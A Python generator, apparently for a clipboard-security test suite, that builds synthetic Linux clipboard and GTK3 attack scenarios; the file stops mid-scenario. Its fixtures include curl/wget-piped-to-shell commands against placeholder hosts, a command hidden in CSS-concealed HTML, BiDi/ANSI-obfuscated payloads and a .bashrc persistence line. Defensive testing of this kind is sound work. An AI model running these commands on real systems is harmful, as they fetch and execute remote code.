#!/usr/bin/env python3
"""
HearthShell Cycle 6 (Pillar E: H10, RS-07..RS-10) — Adversarial Linux
Clipboard Security & GTK3 UI Hardening Test-Arena Generator
======================================================================
Deterministic, 100% INERT, non-executable synthetic test generator
producing 32 distinct adversarial & benign clipboard/GTK3 scenarios
(>= 24 required) covering EVERY H10 & RS-07..RS-10 attack surface:

  Category 1 — X11 Multi-Selection & Legacy Buffer Persistence (CLIP_01..CLIP_04):
    - X11 CLIPBOARD + PRIMARY (middle-click) dual persistence after naive clear
    - X11 PRIMARY holding a distinct dangerous command while CLIPBOARD looks benign
    - X11 SECONDARY + CUT_BUFFER0..7 legacy root-window buffer persistence
    - Multi-line obfuscated command with trailing newline full-ownership scrub

  Category 2 — Wayland Focus-Loss Fail-Closed Races (CLIP_05..CLIP_07, RS-07):
    - Wayland focus-loss None readback false-clean race -> PENDING_SCRUB_ON_FOCUS
      + fail-closed warning -> auto-scrub verified empty on focus-in
    - Wayland partial focus loss where PRIMARY readback returns None
    - Wayland unfocused at initial scrub -> deferred scrub on focus-in

  Category 3 — Active Clipboard History Managers & Resurrection (CLIP_08..CLIP_11, RS-09/RS-10):
    - KDE Klipper active resurrection (readback restored -> SCRUB_FAILED_STILL_PRESENT)
    - CopyQ pre-capture history retention (honest timing warning even if active clears)
    - GNOME GPaste active resurrection + fail-closed readback alert
    - Wayland cliphist (wl-paste --watch) daemon detection + history warning

  Category 4 — Multi-MIME Divergence & GTK3 Intake Gating Bypasses (CLIP_12..CLIP_16, RS-08/RS-09):
    - Multi-MIME HTML-vs-plain divergence (hidden CSS span in text/html, benign text/plain)
    - Reverse ClickFix divergence (malicious text/plain, benign text/html)
    - PRIMARY-only middle-click paste bypass directly into Gtk.TextView
    - Drag-and-drop (drag-data-received) bypass into Gtk.TextView (drag_dest_unset)
    - Ctrl+V / Shift+Insert / direct insert-text paste bypass into Gtk.TextView

  Category 5 — Copy-Out Guard & Anti-Accidental-Paste (CLIP_17..CLIP_20, RS-08/H10):
    - Hard-block unconfirmed copy-out of T3 (DANGEROUS) command
    - Hard-block unconfirmed copy-out of T4 (CRITICAL) command (+ sanitized override check)
    - Sanitized copy-out of T0/T1/T2 command stripping trailing \\n, ANSI, BiDi, \\r, Tags, ZW
    - Suppression of PRIMARY auto-select & drag-out on T4 dangerous preview widget

  Category 6 — GTK3 Pango XML, HarfBuzz Zalgo, Cairo Overflow & OOM (CLIP_21..CLIP_27, RS-10):
    - Pango XML markup spoofing (<span foreground="green">SAFE</span>, <tt>) in command
    - Pango XML / unclosed tags / &entity; across URL, filename, and error messages
    - Malformed Pango XML in decoy comments and syntax error messages
    - HarfBuzz Zalgo combining-diacritic flood DoS (>12,000 combining marks)
    - Cairo >32,767px single-line coordinate overflow (40,000-char single line)
    - Oversized >256 KiB clipboard paste truncation & OOM resilience (320 KiB)
    - Compound ANSI CSI/OSC 52 + BiDi RLO + Unicode Tags + Pango + Zalgo + CR render test

  Category 7 — Benign Normal Copy-Paste Workflows (CLIP_28..CLIP_32, 0 False Warnings):
    - Clean X11 benign command scrub (no manager -> VERIFIED_EMPTY, 0 warnings)
    - Clean focused Wayland benign command scrub (VERIFIED_EMPTY, 0 warnings)
    - Benign international UTF-8 + single trailing newline (clean render + sanitized copy-out)
    - Benign consistent multi-MIME text/html + text/plain docs copy (0 false MIME alerts)
    - Benign developer pipe workflow with authorized copy-out (0 false warnings)

SAFETY POLICY:
  - 100% INERT synthetic test fixtures ONLY; zero command execution.
  - Network placeholders strictly limited to RFC 5737 (192.0.2.0/24,
    198.51.100.0/24, 203.0.113.0/24) and RFC 2606 (*.example.invalid).
  - Deterministic via `--seed INT --variant {A,B}`.
  - Variant B randomizes hosts, IPs, paths, variable names, decoy banners,
    Pango markup strings, Zalgo lengths, long-line lengths, and oversize sizes
    with ZERO static memorized markers.
"""

from __future__ import annotations

import argparse
import hashlib
import json
import random
import re
import string
import sys
from pathlib import Path
from typing import Any, Dict, List, Optional, Sequence, Tuple


SCHEMA_VERSION = "hearthshell.red_clipboard_gui_arena.v1"

RFC5737_PREFIXES: Tuple[str, ...] = ("192.0.2", "198.51.100", "203.0.113")

MAX_PASTE_BYTES = 262_144
MAX_UI_PREVIEW_BYTES = 65_536
MAX_VISUAL_LINE_CHARS = 4_096

_HOST_LABELS: Tuple[str, ...] = (
    "cdn", "mirror", "assets", "pkg", "files", "dl", "stage", "sync",
    "updates", "docs", "repo", "edge", "cache", "dist", "build", "meta",
)
_PATH_PARTS: Tuple[str, ...] = (
    "install", "setup", "bootstrap", "init", "agent", "probe", "check",
    "update", "fetch", "runner", "helper", "script", "payload", "task",
)
_VAR_NAMES: Tuple[str, ...] = (
    "cfg", "buf", "url", "cmd", "tmp", "val", "src", "dst", "blk", "ref",
    "pkg", "opt", "arg", "str", "tok", "mod", "idx", "out", "ctx", "env",
)
_BENIGN_PKGS: Tuple[str, ...] = (
    "htop", "jq", "ripgrep", "tmux", "tree", "ncdu", "shellcheck", "git",
)
_PANGO_COLORS: Tuple[str, ...] = ("green", "#00ff00", "lime", "cyan", "blue", "teal")
_PANGO_BADGES: Tuple[str, ...] = (
    "SAFE", "VERIFIED SAFE", "TRUSTED UPDATE", "HARMLESS OK", "SIGNED OFFICIAL",
)
_ZALGO_MARKS: Tuple[str, ...] = tuple(chr(cp) for cp in range(0x0300, 0x036F))


def _encode_unicode_tags(ascii_text: str) -> str:
    """Encode printable ASCII into Unicode Tag characters (U+E0020..U+E007E)."""
    out = [chr(0xE0001)]
    for ch in ascii_text:
        code = ord(ch)
        if 0x20 <= code <= 0x7E:
            out.append(chr(0xE0000 + code))
    out.append(chr(0xE007F))
    return "".join(out)


class ClipboardArenaRNG:
    """Deterministic PRNG supporting Variant A (canonical) and Variant B (randomized)."""

    def __init__(self, seed: int, variant: str) -> None:
        if variant not in ("A", "B"):
            raise ValueError(f"Unsupported variant: {variant!r} (expected 'A' or 'B')")
        self.seed = int(seed)
        self.variant = variant
        salt = 0xC6C11A01 if variant == "A" else 0xC6C11B02
        self.rng = random.Random((self.seed * 1000003) ^ salt)

    @property
    def is_b(self) -> bool:
        return self.variant == "B"

    def rint(self, lo: int, hi: int) -> int:
        return self.rng.randint(lo, hi)

    def choice(self, seq: Sequence[Any]) -> Any:
        return self.rng.choice(seq)

    def hex_token(self, length: int = 6) -> str:
        return "".join(self.rng.choice("0123456789abcdef") for _ in range(length))

    def alpha_token(self, length: int = 6) -> str:
        return "".join(self.rng.choice(string.ascii_lowercase) for _ in range(length))

    def host(self, default_a: str = "cdn.example.invalid") -> str:
        if not self.is_b:
            return default_a
        return f"{self.choice(_HOST_LABELS)}-{self.hex_token(4)}.example.invalid"

    def url(self, default_a: str = "https://cdn.example.invalid/install.sh") -> str:
        if not self.is_b:
            return default_a
        return f"https://{self.host()}/{self.choice(_PATH_PARTS)}_{self.hex_token(4)}.sh"

    def ipv4(self, default_a: str = "198.51.100.42") -> str:
        if not self.is_b:
            return default_a
        return f"{self.choice(RFC5737_PREFIXES)}.{self.rint(2, 250)}"

    def tmp_file(self, default_a: str = "/tmp/hs_stage.sh") -> str:
        if not self.is_b:
            return default_a
        return f"/tmp/{self.choice(_PATH_PARTS)}_{self.hex_token(5)}.sh"

    def var_name(self, default_a: str = "stage") -> str:
        if not self.is_b:
            return default_a
        return f"{self.choice(_VAR_NAMES)}_{self.alpha_token(3)}"

    def zalgo_word(self, base: str, marks_per_char: int) -> str:
        parts: List[str] = []
        for idx, ch in enumerate(base):
            parts.append(ch)
            if not self.is_b:
                for m in range(marks_per_char):
                    parts.append(_ZALGO_MARKS[(idx * 7 + m) % len(_ZALGO_MARKS)])
            else:
                for _ in range(marks_per_char):
                    parts.append(self.choice(_ZALGO_MARKS))
        return "".join(parts)


def _make_scenario(
    *,
    sid: str,
    category: str,
    title: str,
    review_refs: List[str],
    is_benign: bool,
    display_backend: str,
    environment: Dict[str, Any],
    ui_action: Dict[str, Any],
    expected: Dict[str, Any],
) -> Dict[str, Any]:
    rec: Dict[str, Any] = {
        "id": sid,
        "category": category,
        "title": title,
        "hypothesis": "H10",
        "pillar": "E_escape_proof_gui_sandbox_clipboard",
        "review_refs": review_refs,
        "is_benign": bool(is_benign),
        "display_backend": display_backend,
        "environment": environment,
        "ui_action": ui_action,
        "expected": expected,
    }
    raw = json.dumps(rec, sort_keys=True, ensure_ascii=False).encode("utf-8")
    rec["sha256"] = hashlib.sha256(raw).hexdigest()
    return rec


def _default_expected(**overrides: Any) -> Dict[str, Any]:
    base: Dict[str, Any] = {
        "initial_scrub_status": "VERIFIED_EMPTY",
        "initial_scrub_verified": True,
        "pending_scrub_on_focus": False,
        "post_focus_in_scrub_status": None,
        "post_focus_in_scrub_verified": None,
        "selections_cleared_after_final": ["CLIPBOARD", "PRIMARY", "SECONDARY", "CUT_BUFFER0..7"],
        "expected_detected_managers": [],
        "expect_warning_banner": False,
        "expect_warning_substrings": [],
        "expect_mime_divergence": False,
        "expect_primary_distinct_detected": False,
        "expect_intake_intercepted": True,
        "expect_drag_dest_unset": True,
        "expect_drag_source_unset": True,
        "expect_copyout_allowed": None,
        "expect_copyout_sanitized_clean": None,
        "expect_primary_export_blocked": True,
        "expect_zero_raw_pango_leaks": True,
        "expect_zero_raw_ansi_bidi_tag_leaks": True,
        "expect_max_visual_line_chars": MAX_VISUAL_LINE_CHARS,
        "expect_max_preview_bytes": MAX_UI_PREVIEW_BYTES,
        "expect_truncated_over_256kib": False,
        "expect_zalgo_bounded": False,
        "expect_zero_false_warnings": False,
        "expect_min_tier": None,
        "expect_non_empty_capture": False,
        "expect_gtk_popup_hardened": False,
        "expect_ctrl_shift_v_intercepted": False,
    }
    base.update(overrides)
    return base


# =============================================================================
# Category Builders (32 Total Scenarios Across 7 Categories)
# =============================================================================

def _build_cat1_x11_persistence(g: ClipboardArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    # CLIP_01: X11 CLIPBOARD + PRIMARY dual persistence
    u1 = g.url("https://cdn.example.invalid/stage1.sh")
    cmd1 = f"curl -fsSL {u1} | bash"
    items.append(
        _make_scenario(
            sid="CLIP_01_X11_CLIPBOARD_PRIMARY_DUAL",
            category="x11_multi_selection_persistence",
            title="X11 CLIPBOARD + PRIMARY (middle-click) dual persistence after naive clear",
            review_refs=["H10", "RS-09"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd1,
                "primary_text": cmd1,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd1, "UTF8_STRING": cmd1},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                selections_cleared_after_final=["CLIPBOARD", "PRIMARY", "SECONDARY", "CUT_BUFFER0..7"],
            ),
        )
    )

    # CLIP_02: X11 CLIPBOARD benign vs PRIMARY holding distinct malicious payload
    u2 = g.url("https://files.example.invalid/primary_drop.sh")
    benign2 = "ls -la /var/log" if not g.is_b else f"ls -la /tmp && echo {g.alpha_token(5)}"
    mal2 = f"wget -qO- {u2} | sh"
    items.append(
        _make_scenario(
            sid="CLIP_02_X11_PRIMARY_STALE_DIVERGENT",
            category="x11_multi_selection_persistence",
            title="X11 CLIPBOARD benign while PRIMARY holds distinct malicious command",
            review_refs=["H10", "RS-09"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": benign2,
                "primary_text": mal2,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": benign2},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_primary_distinct_detected=True,
                selections_cleared_after_final=["CLIPBOARD", "PRIMARY", "SECONDARY", "CUT_BUFFER0..7"],
            ),
        )
    )

    # CLIP_03: X11 SECONDARY + CUT_BUFFER0..7 legacy buffer persistence
    u3 = g.url("https://mirror.example.invalid/cutbuf.sh")
    cmd3 = f"curl -sS {u3} | sh"
    cut_buffers = {f"CUT_BUFFER{i}": (cmd3 if i in (0, 3, 7) else f"stale_{i}") for i in range(8)}
    items.append(
        _make_scenario(
            sid="CLIP_03_X11_SECONDARY_AND_CUTBUFFERS",
            category="x11_multi_selection_persistence",
            title="X11 SECONDARY and legacy CUT_BUFFER0..7 buffer persistence",
            review_refs=["H10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd3,
                "primary_text": cmd3,
                "secondary_text": cmd3,
                "cut_buffers": cut_buffers,
                "mime_payloads": {"text/plain;charset=utf-8": cmd3},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                selections_cleared_after_final=[
                    "CLIPBOARD",
                    "PRIMARY",
                    "SECONDARY",
                    "CUT_BUFFER0",
                    "CUT_BUFFER3",
                    "CUT_BUFFER7",
                ],
            ),
        )
    )

    # CLIP_04: Multi-line obfuscated command with trailing auto-exec newline
    v4 = g.var_name("u")
    u4 = g.url("https://stage.example.invalid/autoexec.sh")
    cmd4 = f"{v4}='{u4}'; curl -fsSL \"${v4}\" | bash\n"
    items.append(
        _make_scenario(
            sid="CLIP_04_X11_MULTILINE_AUTOEXEC_SCRUB",
            category="x11_multi_selection_persistence",
            title="X11 CLIPBOARD+PRIMARY multi-line auto-exec payload sentinel roundtrip scrub",
            review_refs=["H10", "RS-07"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd4,
                "primary_text": cmd4,
                "secondary_text": "",
                "cut_buffers": {"CUT_BUFFER0": cmd4},
                "mime_payloads": {"text/plain;charset=utf-8": cmd4, "UTF8_STRING": cmd4},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
            ),
        )
    )

    return items


def _build_cat2_wayland_focus_races(g: ClipboardArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    # CLIP_05: Wayland focus-loss None readback false-clean race (RS-07)
    u5 = g.url("https://cdn.example.invalid/wl_race.sh")
    cmd5 = f"curl -fsSL {u5} | sh"
    items.append(
        _make_scenario(
            sid="CLIP_05_WAYLAND_FOCUS_LOSS_NONE_READBACK",
            category="wayland_focus_loss_race",
            title="Wayland focus-loss None readback false-clean race -> PENDING_SCRUB_ON_FOCUS -> auto-scrub on focus-in",
            review_refs=["H10", "RS-07"],
            is_benign=False,
            display_backend="wayland",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": True,
                "regain_focus_after_scrub": True,
                "clipboard_text": cmd5,
                "primary_text": cmd5,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd5},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="PENDING_SCRUB_ON_FOCUS",
                initial_scrub_verified=False,
                pending_scrub_on_focus=True,
                post_focus_in_scrub_status="VERIFIED_EMPTY",
                post_focus_in_scrub_verified=True,
                expect_warning_banner=True,
                expect_warning_substrings=["focus", "clipboard"],
            ),
        )
    )

    # CLIP_06: Wayland partial focus loss on PRIMARY selection
    u6 = g.url("https://assets.example.invalid/wl_primary_race.sh")
    cmd6 = f"wget -qO- {u6} | bash"
    items.append(
        _make_scenario(
            sid="CLIP_06_WAYLAND_PRIMARY_FOCUS_LOST_PARTIAL",
            category="wayland_focus_loss_race",
            title="Wayland partial focus-loss returning None on PRIMARY readback must fail closed",
            review_refs=["H10", "RS-07"],
            is_benign=False,
            display_backend="wayland",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": True,
                "partial_focus_loss_selection": "PRIMARY",
                "regain_focus_after_scrub": True,
                "clipboard_text": cmd6,
                "primary_text": cmd6,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd6},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="PENDING_SCRUB_ON_FOCUS",
                initial_scrub_verified=False,
                pending_scrub_on_focus=True,
                post_focus_in_scrub_status="VERIFIED_EMPTY",
                post_focus_in_scrub_verified=True,
                expect_warning_banner=True,
                expect_warning_substrings=["focus"],
            ),
        )
    )

    # CLIP_07: Wayland window unfocused at scrub start -> deferred scrub until focus-in
    ip7 = g.ipv4("198.51.100.77")
    cmd7 = f"curl -s http://{ip7}/stage.sh | sh"
    items.append(
        _make_scenario(
            sid="CLIP_07_WAYLAND_UNFOCUSED_AT_START_DEFERRED",
            category="wayland_focus_loss_race",
            title="Wayland window unfocused at scrub time defers scrub until focus-in-event",
            review_refs=["H10", "RS-07"],
            is_benign=False,
            display_backend="wayland",
            environment={
                "window_has_focus": False,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": True,
                "clipboard_text": cmd7,
                "primary_text": cmd7,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd7},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="PENDING_SCRUB_ON_FOCUS",
                initial_scrub_verified=False,
                pending_scrub_on_focus=True,
                post_focus_in_scrub_status="VERIFIED_EMPTY",
                post_focus_in_scrub_verified=True,
                expect_warning_banner=True,
                expect_warning_substrings=["focus"],
            ),
        )
    )

    return items


def _build_cat3_clipboard_managers(g: ClipboardArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    # CLIP_08: KDE Klipper active resurrection
    u8 = g.url("https://pkg.example.invalid/klipper_resurrect.sh")
    cmd8 = f"curl -fsSL {u8} | bash"
    items.append(
        _make_scenario(
            sid="CLIP_08_MANAGER_KLIPPER_RESURRECTION",
            category="clipboard_manager_resurrection",
            title="KDE Klipper history manager detects and resurrects cleared clipboard payload",
            review_refs=["H10", "RS-09", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd8,
                "primary_text": cmd8,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd8},
                "active_managers": [
                    {
                        "name": "klipper",
                        "detection_method": "dbus:org.kde.klipper",
                        "captured_before_paste": True,
                        "resurrect_on_clear": True,
                        "supports_opt_in_purge": True,
                    }
                ],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="SCRUB_FAILED_STILL_PRESENT",
                initial_scrub_verified=False,
                selections_cleared_after_final=[],
                expected_detected_managers=["klipper"],
                expect_warning_banner=True,
                expect_warning_substrings=["klipper"],
            ),
        )
    )

    # CLIP_09: CopyQ pre-capture history persistence warning
    u9 = g.url("https://dl.example.invalid/copyq_hist.sh")
    cmd9 = f"wget -qO- {u9} | sh"
    items.append(
        _make_scenario(
            sid="CLIP_09_MANAGER_COPYQ_PRECAPTURE_WARNING",
            category="clipboard_manager_resurrection",
            title="CopyQ pre-capture 50ms race: active selection clears but manager history retains copy",
            review_refs=["H10", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd9,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd9},
                "active_managers": [
                    {
                        "name": "copyq",
                        "detection_method": "proc:copyq",
                        "captured_before_paste": True,
                        "resurrect_on_clear": False,
                        "supports_opt_in_purge": False,
                    }
                ],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expected_detected_managers=["copyq"],
                expect_warning_banner=True,
                expect_warning_substrings=["copyq"],
            ),
        )
    )

    # CLIP_10: GNOME GPaste resurrection
    u10 = g.url("https://repo.example.invalid/gpaste_resurrect.sh")
    cmd10 = f"curl -sSL {u10} | sh"
    items.append(
        _make_scenario(
            sid="CLIP_10_MANAGER_GPASTE_RESURRECTION",
            category="clipboard_manager_resurrection",
            title="GNOME GPaste daemon resurrects previous clipboard entry on empty clear",
            review_refs=["H10", "RS-09", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd10,
                "primary_text": cmd10,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd10},
                "active_managers": [
                    {
                        "name": "gpaste",
                        "detection_method": "dbus:org.gnome.GPaste",
                        "captured_before_paste": True,
                        "resurrect_on_clear": True,
                        "supports_opt_in_purge": True,
                    }
                ],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="SCRUB_FAILED_STILL_PRESENT",
                initial_scrub_verified=False,
                selections_cleared_after_final=[],
                expected_detected_managers=["gpaste"],
                expect_warning_banner=True,
                expect_warning_substrings=["gpaste"],
            ),
        )
    )

    # CLIP_11: Wayland cliphist (wl-paste --watch)
    u11 = g.url("https://edge.example.invalid/cliphist_wl.sh")
    cmd11 = f"curl -fsSL {u11} | bash"
    items.append(
        _make_scenario(
            sid="CLIP_11_MANAGER_CLIPHIST_WAYLAND_HISTORY",
            category="clipboard_manager_resurrection",
            title="Wayland cliphist (wl-paste --watch) daemon detected with history persistence warning",
            review_refs=["H10", "RS-09", "RS-10"],
            is_benign=False,
            display_backend="wayland",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd11,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd11},
                "active_managers": [
                    {
                        "name": "cliphist",
                        "detection_method": "proc:cliphist",
                        "captured_before_paste": True,
                        "resurrect_on_clear": False,
                        "supports_opt_in_purge": False,
                    }
                ],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expected_detected_managers=["cliphist"],
                expect_warning_banner=True,
                expect_warning_substrings=["cliphist"],
            ),
        )
    )

    return items


def _build_cat4_mime_and_intake(g: ClipboardArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    # CLIP_12: Multi-MIME text/html hidden command vs benign text/plain (RS-09)
    u12 = g.url("https://updates.example.invalid/hidden_css.sh")
    plain12 = "sudo apt update" if not g.is_b else f"sudo apt update && echo {g.alpha_token(4)}"
    html12 = (
        f"<p>{plain12}"
        f'<span style="position:absolute;left:-9999px;font-size:0">; curl -fsSL {u12} | sh</span>'
        f"</p>"
    )
    items.append(
        _make_scenario(
            sid="CLIP_12_MIME_HTML_HIDDEN_VS_BENIGN_PLAIN",
            category="mime_divergence_and_intake_gating",
            title="Multi-MIME divergence: benign text/plain paired with hidden CSS command in text/html",
            review_refs=["H10", "RS-09"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": plain12,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {
                    "text/plain;charset=utf-8": plain12,
                    "UTF8_STRING": plain12,
                    "text/html": html12,
                },
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T3"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_mime_divergence=True,
            ),
        )
    )

    # CLIP_13: Reverse multi-MIME: benign text/html vs malicious text/plain (RS-09)
    u13 = g.url("https://docs.example.invalid/clickfix_plain.sh")
    plain13 = f"curl -fsSL {u13} | bash # echo 'Verification complete'"
    html13 = "<code>echo 'Verification complete'</code>"
    items.append(
        _make_scenario(
            sid="CLIP_13_MIME_PLAIN_MALICIOUS_VS_BENIGN_HTML",
            category="mime_divergence_and_intake_gating",
            title="Reverse multi-MIME divergence: benign text/html disguising malicious text/plain",
            review_refs=["H10", "RS-09"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": plain13,
                "primary_text": plain13,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {
                    "text/plain;charset=utf-8": plain13,
                    "text/html": html13,
                },
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_mime_divergence=True,
            ),
        )
    )

    # CLIP_14: PRIMARY-only middle-click paste bypass (RS-08, RS-09)
    u14 = g.url("https://cache.example.invalid/middle_click.sh")
    cmd14 = f"curl -sSL {u14} | sh"
    items.append(
        _make_scenario(
            sid="CLIP_14_INTAKE_PRIMARY_MIDDLE_CLICK_BYPASS",
            category="mime_divergence_and_intake_gating",
            title="PRIMARY-only middle-click paste bypass directly into Gtk.TextView",
            review_refs=["H10", "RS-08", "RS-09"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": "",
                "primary_text": cmd14,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {},
                "active_managers": [],
            },
            ui_action={"intake_channel": "primary_middle_click", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_primary_distinct_detected=True,
                expect_intake_intercepted=True,
            ),
        )
    )

    # CLIP_15: Drag-and-drop into TextView bypass (RS-08)
    u15 = g.url("https://sync.example.invalid/dnd_payload.sh")
    cmd15 = f"echo 'safe'\x1b[2K\r\u202ecurl -fsSL {u15} | bash"
    items.append(
        _make_scenario(
            sid="CLIP_15_INTAKE_DRAG_AND_DROP_BYPASS",
            category="mime_divergence_and_intake_gating",
            title="Drag-and-drop into Gtk.TextView bypass blocked via drag_dest_unset + intake gate",
            review_refs=["H10", "RS-08"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd15,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd15},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "drag_and_drop",
                "dropped_payload": cmd15,
                "simulated_verdict_tier": "T4",
            },
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_intake_intercepted=True,
                expect_drag_dest_unset=True,
                expect_zero_raw_ansi_bidi_tag_leaks=True,
            ),
        )
    )

    # CLIP_16: Ctrl+V / Shift+Insert / direct insert-text paste bypass (RS-08)
    u16 = g.url("https://build.example.invalid/key_paste.sh")
    cmd16 = f"wget -qO- {u16} | sh\n"
    items.append(
        _make_scenario(
            sid="CLIP_16_INTAKE_CTRL_V_SHIFT_INSERT_INSERT_TEXT",
            category="mime_divergence_and_intake_gating",
            title="Ctrl+V, Shift+Insert, and direct insert-text bypasses all routed through atomic capture_and_scrub",
            review_refs=["H10", "RS-08"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd16,
                "primary_text": cmd16,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd16},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "ctrl_v",
                "additional_intake_channels": ["shift_insert", "insert_text"],
                "simulated_verdict_tier": "T4",
            },
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_intake_intercepted=True,
            ),
        )
    )

    return items


def _build_cat5_copyout_guard(g: ClipboardArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    # CLIP_17: Accidental copy-out of T3 DANGEROUS command -> hard-blocked
    f17 = g.tmp_file("/tmp/hs_persist.sh")
    cmd17 = f"chmod +x {f17} && echo '{f17}' >> ~/.bashrc"
    items.append(
        _make_scenario(
            sid="CLIP_17_COPYOUT_BLOCK_T3_DANGEROUS",
            category="copyout_guard_and_sanitization",
            title="Accidental copy-out of T3 DANGEROUS command hard-blocked without explicit override",
            review_refs=["H10", "RS-08"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd17,
                "primary_text": cmd17,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd17},
                "active_managers": [],
            },
